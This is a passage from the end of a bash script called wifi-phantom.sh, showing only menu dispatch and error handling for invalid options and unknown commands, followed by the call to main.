                    15) exit 0 ;;
                    *)  printf "  ${Y}Invalid option${N}\n" ;;
                esac
            else
                err "Unknown command: $cmd"
                printf "  Use: ./wifi-phantom.sh help\n"
            fi
            ;;
    esac

    # Interactive mode: loop back to menu
    if [ -z "$cmd" ]; then
        pause
    fi
}

main "$@"
